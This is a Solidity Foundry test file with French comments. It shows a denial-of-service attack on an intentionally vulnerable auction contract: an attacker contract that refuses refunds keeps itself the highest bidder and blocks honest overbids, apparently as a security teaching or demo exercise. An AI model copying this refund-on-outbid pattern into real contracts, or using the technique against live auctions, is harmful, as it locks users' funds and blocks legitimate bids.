// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {DoSAuction} from "../../../src/auction/vulnerable/DoSAuction.sol";
import {RejectingBidder} from "../../../src/attackers/RejectingBidder.sol";

contract DoSAttackTest is Test {
    DoSAuction public auction;
    RejectingBidder public attacker;

    address public seller;
    address public honestBidder;

    uint256 public auctionId;

    function setUp() public {
        seller = makeAddr("seller");
        honestBidder = makeAddr("honestBidder");

        auction = new DoSAuction();
        attacker = new RejectingBidder(auction);

        vm.prank(seller);
        auctionId = auction.createAuction("Ordinateur portable", 0.1 ether, 1 days);
    }

    function test_AttackerCanPlaceBid() public {
        vm.deal(address(attacker), 2 ether);

        attacker.placeBid{value: 1 ether}(auctionId);

        (,,,, address highestBidder, uint256 highestBid,,) = auction.auctions(auctionId);

        assertEq(highestBidder, address(attacker));
        assertEq(highestBid, 1 ether);
    }

    function test_Exploit_DoS() public {
        // L'attaquant place une enchere.
        vm.deal(address(attacker), 2 ether);
        attacker.placeBid{value: 1 ether}(auctionId);

        // L'utilisateur honnete recoit 2 ETH.
        vm.deal(honestBidder, 2 ether);

        // La surenchere doit echouer a cause du remboursement.
        vm.expectRevert(abi.encodeWithSignature("Error(string)", "Remboursement echoue"));
        vm.prank(honestBidder);
        auction.bid{value: 2 ether}(auctionId);

        // L'attaquant reste le meilleur encherisseur.
        (,,,, address highestBidder, uint256 highestBid,,) = auction.auctions(auctionId);

        assertEq(highestBidder, address(attacker));
        assertEq(highestBid, 1 ether);

        // Les fonds de la premiere enchere restent dans le contrat.
        assertEq(address(auction).balance, 1 ether);
    }
}
